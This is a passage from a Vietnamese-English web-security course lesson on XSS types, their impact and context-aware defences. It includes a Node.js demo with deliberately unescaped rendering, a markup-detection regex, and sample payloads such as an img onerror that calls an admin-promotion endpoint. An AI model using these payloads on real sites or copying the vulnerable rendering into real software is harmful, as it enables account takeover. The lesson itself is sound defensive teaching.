  <div class="kv"><span class="k">Session Riding</span><span class="v">Using XSS inside a victim's tab to send authenticated same-origin requests with the victim's cookies — succeeding even when cookies are marked <code>HttpOnly</code>.</span></div>
  <div class="kv"><span class="k">Context-aware output encoding</span><span class="v">Escaping or validating data specifically for the parser at the output location (HTML text, quoted attribute, URL scheme, inline JSON, or DOM Text node).</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li>XSS occurs when untrusted user data crosses into HTML/JavaScript inside the victim's browser, defeating the Same-Origin Policy from within.</li>
  <li>Know all three types cold: <strong>Stored</strong> hides in storage and hits every viewer (including admins via Blind Stored XSS); <strong>Reflected</strong> travels in a link/request; <strong>DOM-based</strong> runs purely in browser JS and can completely bypass server logs and WAFs via <code>location.hash</code>.</li>
  <li>Parameterized SQL queries stop SQLi but do <strong>not</strong> stop Stored XSS; <code>HttpOnly</code> cookies reduce raw cookie theft but do <strong>not</strong> stop Session Riding or DOM CSRF token theft.</li>
  <li>Defend by matching the exact output context: HTML-escape body and <em>quoted</em> attributes, allowlist <code>http:</code>/<code>https:</code> (or single-<code>/</code> relative paths rejecting <code>//</code> and <code>/&#92;</code>) for URLs, escape <code>&lt;</code> as <code>&#92;u003c</code> for inline JSON inside <code>&lt;script&gt;</code>, and prefer <code>textContent</code> over <code>innerHTML</code>.</li>
  <li>Never rely on regex blacklists stripping <code>&lt;script&gt;</code> or HTML-encoding before saving to the database — encode at output time (or sanitize with DOMPurify when rich HTML is required).</li>
  <li>Lock down every fix with automated regression tests and layer on React/Thymeleaf auto-escaping, <code>nosniff</code>, <code>HttpOnly</code>, Content Security Policy (CSP), and Trusted Types.</li>
</ul>

<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Cross-Site Scripting Prevention Cheat Sheet</span><span class="lc-sub">The authoritative developer reference on context-aware output encoding rules across HTML, attributes, URLs, CSS, and JavaScript.</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security/cross-site-scripting" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy: Cross-Site Scripting (XSS)</span><span class="lc-sub">Free interactive labs covering Reflected, Stored, DOM-based XSS, context breakouts, and real impact scenarios in a safe sandbox.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/data/definitions/79.html" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">MITRE CWE-79: Improper Neutralization of Input During Web Page Generation</span><span class="lc-sub">Official taxonomy and technical specification for Cross-Site Scripting mapped to OWASP Top 10 Injection.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-2-2-react">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">Next lesson: 2.2 — XSS in React and Next.js</span><span class="lc-sub">Learn what React auto-escapes for you, and the exact pitfalls (dangerouslySetInnerHTML, javascript: hrefs, SSR state) that still open XSS.</span></span>
</a>
<a class="link-card" href="/courses/web-foundations">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">Related course: Web Foundations</span><span class="lc-sub">Refresh HTML parsing, DOM tree mechanics, URLs, and how browsers render pages from scratch.</span></span>
</a>
</div>

<div class="ml-vi">
<span class="eyebrow">Chương 2 · Bài 2.1 · Cross-site scripting (XSS)</span>
<h2>XSS xảy ra khi dữ liệu không tin cậy chạy thành JavaScript ngay trong trình duyệt của nạn nhân</h2>
<p class="lead">Chương 1 đã chỉ ra điều gì xảy ra khi dữ liệu người dùng vượt ranh giới sang mã lệnh ở <strong>phía máy chủ</strong> (SQL, NoSQL, lệnh hệ điều hành). Chương 2 lật sang phía bên kia của đường truyền: <strong>trình duyệt của chính nạn nhân</strong>. Trong bài này, bạn sẽ hiểu gốc rễ của <strong>Cross-Site Scripting (XSS — chèn kịch bản liên trang</strong>, mã danh mục <strong>CWE-79</strong>, nằm trong <strong>A05:2025 Injection</strong>, trước đây là <strong>A03:2021 Injection</strong>), phân biệt rạch ròi ba loại <strong>Stored (Lưu trữ)</strong>, <strong>Reflected (Phản xạ)</strong> và <strong>DOM-based (Dựa trên DOM)</strong>, nhìn tận mắt hậu quả thật vượt xa hộp thoại <code>alert(1)</code> — kể cả vì sao cookie bật <code>HttpOnly</code> vẫn không chặn được chiếm quyền — rồi tự tay vá theo ngữ cảnh trên cả Node.js và Spring Boot.</p>

<div class="callout warn"><strong>Luật đạo đức đặt lên trước:</strong> mọi payload (chuỗi tấn công thử nghiệm) trong bài này chỉ chạy trong các script Node.js cục bộ hoặc máy chủ thử gắn cố định vào địa chỉ <code>127.0.0.1</code> trên chính máy bạn. Tuyệt đối không thử chèn script vào cổng thông tin trường, web đồ án của nhóm khác hay bất kỳ trang web thật nào khi không sở hữu và không có văn bản cho phép.</div>

<h3>Bản chất của XSS: tờ giấy ghi chú bị đọc lên loa như mệnh lệnh chính thức</h3>
<p>Hãy tưởng tượng bảng thông báo ở khu ký túc xá đại học. Sinh viên nào cũng được ghim tờ giấy ghi chú (<strong>dữ liệu — data</strong>): <em>"Máy chiếu phòng B301 đã sửa xong."</em> Nhưng toà nhà có một quy ước đặc biệt: tờ giấy nào có viền kẻ đỏ sẽ được anh bảo vệ coi là <strong>thông báo chính thức của ban quản lý</strong> và đọc thẳng lên loa phát thanh như mệnh lệnh bắt buộc. Một hôm, kẻ xấu ghim một tờ giấy ghi chú tự vẽ viền đỏ ghi rằng: <em>"Mọi người nộp ngay thẻ từ phòng cho bàn lễ tân số 2."</em> Anh bảo vệ không thể phân biệt ai là người vẽ viền đỏ, nên đọc nguyên văn lệnh giả đó với toàn bộ uy tín của ban quản lý.</p>
<p>Trình duyệt web chính là anh bảo vệ ấy. Khi ứng dụng của bạn dựng trang HTML (hoặc cập nhật giao diện bằng JavaScript) bằng cách ghép thẳng chuỗi người dùng nhập vào tài liệu HTML, bộ phân tích HTML (HTML parser) của trình duyệt <strong>không có cách nào tách bạch</strong> đâu là thẻ do lập trình viên viết (<strong>mã / đánh dấu — code / markup</strong>) và đâu là chữ người dùng gõ (<strong>dữ liệu — data</strong>). Chỉ cần vài dấu câu như <code>&lt;</code>, <code>&gt;</code>, <code>"</code>, <code>'</code> — hoặc một đường link bắt đầu bằng <code>javascript:</code> — dữ liệu người dùng tự vẽ được "viền đỏ" và chạy thành mã JavaScript tuỳ ý ngay trong tab trình duyệt của nạn nhân.</p>

<p><strong>Vì sao việc chạy được JavaScript bên trong tab của một trang web lại nguy hiểm đến vậy?</strong> Trình duyệt bảo vệ người dùng bằng hàng rào nền tảng gọi là <strong>Same-Origin Policy (SOP — Chính sách cùng nguồn gốc)</strong>. Một <strong>origin (nguồn gốc)</strong> là bộ ba chính xác gồm <code>giao thức + tên miền + cổng</code> (ví dụ <code>https://labflow.local:443</code>). Nhờ SOP, một đoạn script đặt trên <code>https://evil.example</code> bị cấm đọc cây HTML của <code>https://labflow.local</code>, cấm đọc <code>localStorage</code> của nó và cấm đọc kết quả API đã đăng nhập của nó. <strong>XSS phá vỡ SOP ngay từ bên trong</strong>: vì mã độc chạy <em>bên trong</em> chính trang HTML do <code>https://labflow.local</code> trả về, trình duyệt tin đó là code chính chủ và trao cho nó toàn bộ quyền hạn mà <code>labflow.local</code> đang có.</p>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-2-1-cac-loai-a1.webp" alt="Ba luồng song song minh hoạ Stored XSS đi qua cơ sở dữ liệu tới nhiều nạn nhân, Reflected XSS bật lại từ máy chủ qua một đường link bẫy, và DOM-based XSS bỏ qua máy chủ để chạy thẳng trong JavaScript của trình duyệt."></p>
<p><em>Hình trên:</em> ba con đường đưa JavaScript độc vào trình duyệt nạn nhân. Luồng trên (<strong>Stored XSS</strong>): mã độc được lưu vào cơ sở dữ liệu rồi phát tới mọi người dùng mở trang xem bản ghi đó. Luồng giữa (<strong>Reflected XSS</strong>): mã độc nằm trong một đường link bẫy, bật qua máy chủ vào phản hồi HTML và trúng người bấm link. Luồng dưới (<strong>DOM-based XSS</strong>): máy chủ trả về một trang hoàn toàn sạch, nhưng JavaScript trên trình duyệt lại lấy dữ liệu không tin cậy (như phần <code>#fragment</code> sau dấu <code>#</code> trên URL) đổ thẳng vào API nguy hiểm.</p>

<table>
  <thead>
    <tr>
      <th>Tiêu chí</th>
      <th>Stored XSS (XSS lưu trữ)</th>
      <th>Reflected XSS (XSS phản xạ)</th>
      <th>DOM-based XSS (XSS dựa trên DOM)</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>Payload nằm ở đâu</strong></td>
      <td>Lưu bền vững trong cơ sở dữ liệu, bộ đệm (cache), kho tệp hoặc bảng xem log.</td>
      <td>Gói gọn trong một request HTTP duy nhất (tham số URL, đường dẫn hoặc form POST).</td>
      <td>Nằm ở nguồn phía trình duyệt (<code>location.hash</code>, <code>location.search</code>, <code>postMessage</code>, <code>window.name</code>).</td>
    </tr>
    <tr>
      <td><strong>Máy chủ có in payload vào HTML không?</strong></td>
      <td>Có (hoặc API trả JSON thô rồi frontend chèn không an toàn).</td>
      <td>Có — máy chủ in thẳng tham số từ request vào phản hồi HTML.</td>
      <td><strong>Không</strong> — máy chủ có thể trả về trang HTML tĩnh sạch 100%.</td>
    </tr>
    <tr>
      <td><strong>Nạn nhân dính bẫy bằng cách nào</strong></td>
      <td>Chỉ cần ghé trang bình thường (bình luận, hồ sơ, trang quản trị) — không cần bấm link lạ.</td>
      <td>Bấm vào đường link bẫy hoặc mở trang chứa form ẩn tự gửi qua tin nhắn, email lừa đảo.</td>
      <td>Bấm vào đường link bẫy (thường có phần <code>#...</code>) hoặc tương tác với tab/iframe độc hại.</td>
    </tr>
    <tr>
      <td><strong>Mức độ lan truyền</strong></td>
      <td>Cao nhất — đăng một lần có thể tấn công hàng trăm, hàng nghìn người xem, kể cả quản trị viên.</td>
      <td>Theo mục tiêu — trúng từng người mở đúng đường link đó.</td>
      <td>Theo mục tiêu hoặc lưu trữ cục bộ; khó phát hiện nhất vì ẩn khỏi log máy chủ và tường lửa WAF.</td>
    </tr>
  </tbody>
</table>

<h3>Loại 1 — Stored XSS (XSS lưu trữ): cái bẫy nằm sẵn trong cơ sở dữ liệu</h3>
<p><strong>Stored XSS</strong> (còn gọi là <strong>Persistent XSS — XSS bền vững</strong>) xảy ra khi ứng dụng nhận dữ liệu người dùng, cất nó vào kho lưu trữ — thường là PostgreSQL, MySQL, SQLite, MongoDB hoặc tệp tải lên — rồi sau đó hiển thị nguyên văn ra màn hình của người khác mà không mã hoá. Hãy chú ý mối nối cực quan trọng với Chương 1: <strong>truy vấn SQL tham số hoá chặn được SQL injection, nhưng KHÔNG chặn được Stored XSS</strong>. Câu lệnh <code>INSERT</code> chuẩn bị sẵn hoàn toàn vui vẻ lưu chuỗi <code>&lt;img src=x onerror="..."&gt;</code> như một đoạn chữ bình thường vào cột <code>TEXT</code>. Quả bom chỉ phát nổ ở bước sau khi trang web in chuỗi đó ra HTML mà quên thoát ký tự.</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Kẻ xấu gửi dữ liệu độc</span><span class="lz-d">Ở mục bình luận phòng lab hoặc ghi chú đặt phòng của LabFlow, Mallory gửi <code>&lt;img src=x onerror="fetch('/api/admin/promote?u=mallory')"&gt;</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">CSDL lưu lại nguyên vẹn</span><span class="lz-d">Backend dùng <code>INSERT</code> tham số hoá. Không hề có lỗi SQL; chuỗi HTML thô nằm yên trong bảng <code>comments</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Nạn nhân mở trang bình thường</span><span class="lz-d">Giảng viên hoặc quản trị viên mở <code>/rooms/B301</code> hay <code>/admin/bookings</code> — thao tác hoàn toàn bình thường, không hề bấm link lạ nào.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Trình duyệt chạy mã độc</span><span class="lz-d">Trang web in thẳng chuỗi từ CSDL ra HTML. Ảnh <code>x</code> tải lỗi, kích hoạt ngay <code>onerror</code> dưới đúng phiên đăng nhập của quản trị viên.</span></div>
</div>

<p><strong>Điều gì xảy ra nếu payload không hề chạy trên màn hình của kẻ xấu?</strong> Biến thể đó gọi là <strong>Blind Stored XSS (XSS lưu trữ mù)</strong>. Hãy nghĩ tới form "Gửi phản hồi / Báo lỗi" trong đồ án nhóm SWP391 hoặc chuỗi <code>User-Agent</code> được ghi vào trang xem log nội bộ. Kẻ xấu gửi payload xong chỉ thấy câu <em>"Cảm ơn bạn đã góp ý!"</em> — chẳng có gì hiện ra trên máy hắn. Vài tiếng sau, nhân viên hỗ trợ hoặc quản trị viên mở bảng điều khiển nội bộ để duyệt phản hồi, và JavaScript của kẻ xấu âm thầm chạy ngay trong cổng quản trị có quyền cao nhất. Vì vậy, phải mã hoá đầu ra ở <em>mọi</em> giao diện, đặc biệt là trang admin và trang xem log nội bộ.</p>

<h3>Loại 2 — Reflected XSS (XSS phản xạ): cái bẫy giấu trong một đường link trông rất thật</h3>
<p><strong>Reflected XSS (XSS phản xạ)</strong> xảy ra khi máy chủ đọc một giá trị từ request HTTP gửi lên — ví dụ từ khoá tìm kiếm <code>?q=...</code>, thông báo lỗi <code>?error=...</code> hay tên người dùng trên trang báo đặt lại mật khẩu — rồi in thẳng lại vào trang HTML trả về mà không thoát ký tự. Dữ liệu không hề lưu vào CSDL; payload chỉ sống trong đúng một vòng gửi request và nhận response đó.</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Tìm chỗ in lại chưa thoát ký tự</span><span class="lz-d">Trang <code>/search?q=Lab</code> in ra <code>&lt;p&gt;No rooms matched: Lab&lt;/p&gt;</code> mà không HTML-escape biến <code>q</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Tạo link mang đúng tên miền thật</span><span class="lz-d">Mallory tạo URL <code>https://labflow.local/search?q=%3Csvg%20onload%3D%22...%22%3E</code> — tên miền hoàn toàn chính chủ.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Dụ nạn nhân bấm link</span><span class="lz-d">Mallory gửi link vào nhóm chat lớp: "Cậu xem hộ mình sao tìm phòng cứ báo lỗi với?" Nạn nhân bấm khi đang đăng nhập sẵn.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Máy chủ phản xạ, trình duyệt chạy</span><span class="lz-d">Máy chủ giải mã rồi in thẳng <code>&lt;svg onload="..."&gt;</code> vào HTML trả về. Trình duyệt nạn nhân chạy mã độc ngay trong <code>labflow.local</code>.</span></div>
</div>

<p><strong>Hiểu lầm kinh điển — Reflected XSS khác Self-XSS ở đâu?</strong> Người mới học hay chủ quan: <em>"Ai rảnh đâu mà tự gõ đoạn mã quái dị đó vào ô tìm kiếm để tự hại mình!"</em> Nói vậy là nhầm Reflected XSS với <strong>Self-XSS (tự chèn mã cho chính mình)</strong> — kiểu chỉ nổ khi nạn nhân tự dán code vào DevTools Console hoặc trạng thái không chia sẻ được qua mạng. Với Reflected XSS, payload đi gọn trong một đường link bấm được (với <code>GET</code>) hoặc trong một form HTML ẩn tự động submit đặt trên trang của kẻ xấu (với <code>POST</code>). Vì đường link mang đúng tên miền thật và có ổ khoá HTTPS hợp lệ, sinh viên hay nhân viên bận rộn bấm vào rất dễ dàng.</p>

<h3>Loại 3 — DOM-based XSS (XSS dựa trên DOM): máy chủ sạch tinh, lỗi nằm trọn ở JavaScript trên trình duyệt</h3>
<p>Ở các trang web tương tác hiện đại, máy chủ thường chỉ gửi xuống một khung HTML tĩnh kèm tệp JavaScript. Trình duyệt dựng nên một cây các nút HTML trong bộ nhớ gọi là <strong>DOM (Document Object Model — Mô hình đối tượng tài liệu)</strong>, và JavaScript phía trình duyệt đọc dữ liệu từ URL hay trang web để tự cập nhật cây đó. <strong>DOM-based XSS</strong> xảy ra khi JavaScript trên trình duyệt lấy dữ liệu kẻ xấu kiểm soát được từ một <strong>Source (nguồn dữ liệu vào)</strong> rồi đổ thẳng vào một API thực thi nguy hiểm gọi là <strong>Sink (điểm xả / thực thi)</strong> mà không mã hoá hay làm sạch.</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">1. Source (Nguồn không tin cậy)</span><span class="lz-v">Nơi JavaScript trình duyệt đọc dữ liệu kẻ xấu có thể chỉnh: <code>location.hash</code>, <code>location.search</code>, <code>location.href</code>, <code>document.referrer</code>, <code>window.name</code> hoặc dữ liệu từ <code>window.addEventListener('message', ...)</code>.</span></div>
  <div class="lz-layer"><span class="lz-k">2. Máy chủ có thấy không?</span><span class="lz-v">Mọi thứ đứng sau dấu <code>#</code> (<strong>URL fragment</strong> — đọc qua <code>location.hash</code>) <strong>KHÔNG BAO GIỜ được gửi lên máy chủ</strong> trong request HTTP. Log của nginx, middleware Express hay tường lửa WAF phía máy chủ hoàn toàn mù tịt trước payload này.</span></div>
  <div class="lz-layer"><span class="lz-k">3. Sink (Điểm thực thi nguy hiểm)</span><span class="lz-v">Code frontend truyền chuỗi đó vào API phân tích HTML hoặc chạy JS: <code>element.innerHTML</code>, <code>outerHTML</code>, <code>insertAdjacentHTML()</code>, <code>document.write()</code>, <code>eval()</code>, <code>new Function()</code> hoặc <code>location.href = userUrl</code>.</span></div>
  <div class="lz-layer"><span class="lz-k">4. Chạy thẳng trên DOM</span><span class="lz-v">Trình duyệt phân tích mã HTML bị chèn ngay trong cây DOM đang sống và thực thi JavaScript của kẻ xấu — dù bấm "Xem nguồn trang" (View Page Source) chỉ thấy HTML sạch 100%.</span></div>
</div>

<p>Trong mã JavaScript chạy thật trên trình duyệt, ranh giới giữa lỗ hổng DOM XSS và bản vá thường chỉ nằm ở đúng một tên thuộc tính (lưu ý rằng hai bản demo Node.js ở Demo 1 và Demo 3 bên dưới chỉ <em>mô phỏng</em> hành vi DOM này để bạn chạy ngay trên terminal):</p>

<pre><code class="language-javascript"><span class="tok-comment">// Mã JavaScript chạy thật trong trình duyệt (Demo 1 &amp; 3 trên Node.js chỉ mô phỏng DOM)</span>
const params = new URLSearchParams(location.hash.slice(1));
el.innerHTML = params.get('notice');   <span class="tok-comment">// LỖI: trình duyệt phân tích HTML và chạy event handler</span>
el.textContent = params.get('notice'); <span class="tok-comment">// VÁ: ghi thành nút văn bản thuần — thẻ không bao giờ chạy</span></code></pre>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Chỉ bấm "View Page Source" (Xem nguồn trang) hoặc chỉ dựa vào WAF phía máy chủ sẽ bỏ sót hoàn toàn DOM XSS.</strong> "View Page Source" chỉ hiện mã HTML gốc mà máy chủ gửi xuống trước khi JavaScript kịp chạy. Với DOM XSS dùng <code>location.hash</code>, HTML gốc đó sạch bong và log máy chủ chỉ ghi nhận một request <code>GET /rooms/B301</code> bình thường. Muốn bắt được DOM XSS, bạn phải mở tab <em>Elements</em> trong DevTools để xem DOM thật sau khi JS chạy và lần theo đường đi từ Source đến Sink trong mã JavaScript frontend.</p></div>

<h3>Hậu quả thật của XSS — vì sao nó không bao giờ chỉ là một hộp thoại <code>alert(1)</code></h3>
<p>Hầu hết bài hướng dẫn cơ bản đều kiểm chứng XSS bằng cách bật hộp thoại <code>alert(1)</code>. Thói quen đó vô tình khiến nhiều bạn tưởng XSS chỉ là trò đùa bật thông báo gây khó chịu. Thực tế, <code>alert(1)</code> chỉ là <strong>Proof of Concept (PoC — bằng chứng khái niệm)</strong> vô hại để chứng minh kẻ xấu đã chạy được JavaScript tuỳ ý bên trong origin của nạn nhân. Một khi đã chạy được JavaScript trong origin đó, kẻ xấu làm được <strong>mọi thao tác mà chính nạn nhân làm được</strong>, hoàn toàn âm thầm chỉ trong vài mili-giây.</p>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-2-1-cac-loai-a2.webp" alt="Minh hoạ bốn hậu quả thực tế khi JavaScript độc chạy bên trong origin đáng tin cậy của trình duyệt: đánh cắp token, mượn phiên đăng nhập để gọi API quản trị, chèn form đăng nhập giả và tự nhân bản lan truyền như sâu mạng."></p>
<p><em>Hình trên:</em> ổ khoá xanh trên thanh địa chỉ chỉ chứng minh đường truyền được mã hoá HTTPS, chứ không bảo vệ trước đoạn script chạy <em>bên trong</em> trang. Từ bên trong origin đáng tin cậy, một lỗ hổng XSS toả ra bốn hướng tấn công thực tế: đánh cắp token, mượn phiên gọi API quản trị, phủ form đăng nhập giả và tự nhân bản như sâu mạng.</p>

<ul>
  <li><strong>1. Đánh cắp phiên đăng nhập và token:</strong> nếu cookie phiên thiếu cờ <code>HttpOnly</code>, một dòng <code>document.cookie</code> lấy trọn khoá phiên giao cho kẻ xấu. Nghiêm trọng hơn, nhiều ứng dụng SPA hiện đại lưu JWT trong <code>localStorage</code> hoặc <code>sessionStorage</code> — bất kỳ script nào chạy trong cùng origin đều gọi được <code>localStorage.getItem('access_token')</code> và gửi thẳng về máy kẻ xấu (ta sẽ mổ xẻ cách lưu phiên và token ở <a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">Bài 4.2</a> và <a href="/courses/web-security/learn?lessonSlug=sec-4-3-jwt">Bài 4.3</a>).</li>
  <li><strong>2. Session Riding (mượn phiên gọi API thay nạn nhân KỂ CẢ KHI cookie bật <code>HttpOnly</code>):</strong> một hiểu lầm rất hay gặp là cứ bật <code>HttpOnly</code> thì XSS hết đường làm hại. Sai! <code>HttpOnly</code> chỉ chặn JavaScript <em>đọc chữ</em> bên trong cookie. Nó <strong>không</strong> chặn đoạn script trong trang gọi <code>fetch('/api/admin/promote', { method: 'POST', credentials: 'include', ... })</code> — trình duyệt sẽ tự động đính kèm cookie <code>HttpOnly</code> đó vào request! Kể cả khi máy chủ có bắt gửi kèm CSRF token đặt trong thẻ <code>&lt;meta&gt;</code> hay ô ẩn trên trang, XSS cùng origin vẫn đọc ngon lành mã CSRF đó từ DOM rồi gửi kèm lên. Nói cách khác, <strong>XSS xuyên thủng luôn cả lớp chống CSRF</strong> (xem <a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Bài 5.1</a>).</li>
  <li><strong>3. Chèn form đăng nhập giả và ghi phím (Credential Harvesting / Keylogging):</strong> mã độc có thể vẽ một hộp thoại "Phiên đăng nhập đã hết hạn, vui lòng nhập lại mật khẩu" giống hệt giao diện thật ngay trên đúng tên miền chính chủ (ổ khoá HTTPS hợp lệ), hoặc gắn sự kiện <code>input</code> nghe lén từng ký tự mật khẩu, số thẻ nạn nhân gõ.</li>
  <li><strong>4. Sửa nội dung âm thầm và sâu mạng tự nhân bản (XSS Worm):</strong> trên trang thanh toán hoặc quyên góp, mã độc âm thầm đổi số tài khoản hiển thị trên màn hình. Trên mạng xã hội hay diễn đàn, Stored XSS có thể tự gọi API chép chính mình vào hồ sơ hoặc bài viết của từng người xem, biến một bình luận thành con sâu lây lan theo cấp số nhân.</li>
  <li><strong>5. Chiếm quyền quản trị nội bộ qua Blind Stored XSS:</strong> một tài khoản sinh viên bình thường để lại payload trong phiếu hỗ trợ hay tên hiển thị; khi quản trị viên mở màn hình duyệt nội bộ, mã độc âm thầm tạo thêm một tài khoản admin phụ hoặc tải dữ liệu nhạy cảm ra ngoài.</li>
</ul>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Nghĩ rằng bật <code>HttpOnly</code> cho cookie là đã "miễn nhiễm" với XSS.</strong> Bật <code>HttpOnly</code> là lớp phòng thủ chiều sâu cực kỳ quan trọng (nó ngăn kẻ xấu sao chép nguyên chuỗi cookie mang sang máy khác dùng tiếp sau khi nạn nhân đã đóng tab), nên bạn luôn phải bật. Nhưng chừng nào tab của nạn nhân còn mở trên trang bị lỗi, XSS vẫn mượn được phiên (Session Riding), đọc được CSRF token trên DOM, đổi email/mật khẩu hoặc nâng quyền tài khoản kẻ xấu lên admin. Bạn vẫn bắt buộc phải vá tận gốc lỗ hổng XSS.</p></div>

<h3>Chạy thử từng bước trên máy bạn — thấy tận mắt 3 loại XSS và Session Riding</h3>
<p>Hãy chạy bốn script Node.js tự đủ ngay trên máy của bạn (Node.js ≥ 22.13 có sẵn <code>node:sqlite</code> — thấy dòng <code>ExperimentalWarning</code> là bình thường; bản Node 22.5–22.12 cần thêm cờ <code>--experimental-sqlite</code>). Không cần cài thêm gói npm, không cần gọi mạng ngoài.</p>

<h4>Demo 1: Đặt cả Stored, Reflected và DOM-based XSS cạnh nhau</h4>
<p>Hãy quan sát thật kỹ ba chi tiết trong script dưới đây: (1) Stored XSS vẫn xảy ra dù câu lệnh <code>INSERT</code> SQL đã tham số hoá 100%; (2) Reflected XSS in trực tiếp từ tham số URL mà không hề đụng vào SQLite; (3) ở DOM-based XSS, đường dẫn gửi lên máy chủ sạch hoàn toàn (<code>/rooms/B301</code>) vì phần <code>#notice=...</code> không bao giờ rời khỏi trình duyệt. Vì Node.js không có bộ dựng DOM của trình duyệt, hàm <code>clientDomScriptUnsafe</code> mô phỏng dòng mã thật <code>el.innerHTML = params.get('notice')</code> bằng <code>String.replace</code> (bạn cũng có thể chạy bản lab trình duyệt thật trên <code>127.0.0.1:18521</code> ngay sau Demo 2).</p>

<pre><code class="language-javascript"><span class="tok-comment">// Lưu thành 01-ba-loai-xss-lo-hong.mjs rồi chạy: node 01-ba-loai-xss-lo-hong.mjs</span>
import { DatabaseSync } from 'node:sqlite';

const db = new DatabaseSync(':memory:');
db.exec(&#96;
  CREATE TABLE comments (
    id INTEGER PRIMARY KEY,
    room_code TEXT NOT NULL,
    author TEXT NOT NULL,
    body TEXT NOT NULL
  );
&#96;);

<span class="tok-comment">// INSERT tham số hoá chặn được SQLi — nhưng KHÔNG chặn được Stored XSS!</span>
const insertComment = db.prepare(
  'INSERT INTO comments (room_code, author, body) VALUES (?, ?, ?)'
);
const listComments = db.prepare(
  'SELECT author, body FROM comments WHERE room_code = ? ORDER BY id'
);

<span class="tok-comment">// Hàm kiểm tra xem trong chuỗi HTML xuất ra có thẻ/sự kiện thực thi chưa được thoát không</span>
function detectExecutableMarkup(html) {
  const findings = [];
  const scriptRe = /&lt;script&#92;b[^&gt;]*&gt;([&#92;s&#92;S]*?)&lt;&#92;/script&gt;/gi;
  for (const m of html.matchAll(scriptRe)) {
    findings.push('script tag: ' + m[0]);
  }
  const eventRe = /&lt;([a-z][a-z0-9]*)&#92;b[^&gt;]*&#92;s(on[a-z]+)&#92;s*=&#92;s*(?:"([^"]*)"|'([^']*)'|([^&#92;s&gt;]+))/gi;
  for (const m of html.matchAll(eventRe)) {
    const val = m[3] ?? m[4] ?? m[5] ?? '';
    findings.push(&#96;&lt;&#36;{m[1]}&gt; event &#36;{m[2]}="&#36;{val}"&#96;);
  }
  return findings;
}

<span class="tok-comment">// 1. STORED XSS: lưu vào CSDL rồi ghép thô vào HTML cho mọi người xem</span>
function renderRoomPageUnsafe(roomCode) {
  const rows = listComments.all(roomCode);
  const items = rows.map((r) =&gt; &#96;&lt;li&gt;&lt;b&gt;&#36;{r.author}:&lt;/b&gt; &#36;{r.body}&lt;/li&gt;&#96;).join('');
  return &#96;&lt;h1&gt;Room &#36;{roomCode}&lt;/h1&gt;&lt;ul&gt;&#36;{items}&lt;/ul&gt;&#96;;
}

<span class="tok-comment">// 2. REFLECTED XSS: phản xạ thẳng tham số query vào HTML (không lưu vào CSDL)</span>
function renderSearchPageUnsafe(requestUrl) {
  const url = new URL(requestUrl);
  const q = url.searchParams.get('q') ?? '';
  return &#96;&lt;p&gt;No rooms matched: &#36;{q}&lt;/p&gt;&#96;;
}

<span class="tok-comment">// 3. DOM-BASED XSS: máy chủ trả HTML tĩnh sạch; JS trình duyệt đọc location.hash -&gt; innerHTML</span>
function serverStaticRoomShell(requestUrl) {
  const url = new URL(requestUrl);
  <span class="tok-comment">// Request HTTP KHÔNG BAO GIỜ mang phần #fragment (hash) lên máy chủ!</span>
  const sentToServer = url.pathname + url.search;
  const html = '&lt;div id="notice-banner"&gt;&lt;/div&gt;';
  return { sentToServer, html };
}

function clientDomScriptUnsafe(fullBrowserUrl, initialHtml) {
  const url = new URL(fullBrowserUrl);
  const hashParams = new URLSearchParams(url.hash.replace(/^#/, ''));
  const notice = hashParams.get('notice') ?? '';
  <span class="tok-comment">// Mô phỏng DOM sink trên trình duyệt (el.innerHTML = notice) vì Node.js không có DOM</span>
  return initialHtml.replace('&lt;div id="notice-banner"&gt;&lt;/div&gt;', &#96;&lt;div id="notice-banner"&gt;&#36;{notice}&lt;/div&gt;&#96;);
}

console.log('=== 1. STORED XSS (saved in SQLite, runs for every viewer) ===');
insertComment.run('B301', 'cuong', 'May chieu phong B301 hoat dong tot.');
insertComment.run('B301', 'mallory', '&lt;img src=x onerror="fetch(&#92;'/api/admin/promote?u=mallory&#92;')"&gt;');
const storedHtml = renderRoomPageUnsafe('B301');
console.log('[HTML]   ', storedHtml);
console.log('[RESULT] ', detectExecutableMarkup(storedHtml));

console.log('&#92;n=== 2. REFLECTED XSS (lives only in the malicious link) ===');
const reflectedUrl = 'http://127.0.0.1:18521/search?q=' + encodeURIComponent('&lt;svg onload="stealSession()"&gt;');
const reflectedHtml = renderSearchPageUnsafe(reflectedUrl);
console.log('[URL]    ', reflectedUrl);
console.log('[HTML]   ', reflectedHtml);
console.log('[RESULT] ', detectExecutableMarkup(reflectedHtml));

console.log('&#92;n=== 3. DOM-BASED XSS (server never sees #hash; browser JS creates the bug) ===');
const domUrl = 'http://127.0.0.1:18521/rooms/B301#notice=' + encodeURIComponent('&lt;img src=x onerror="exfilToken()"&gt;');
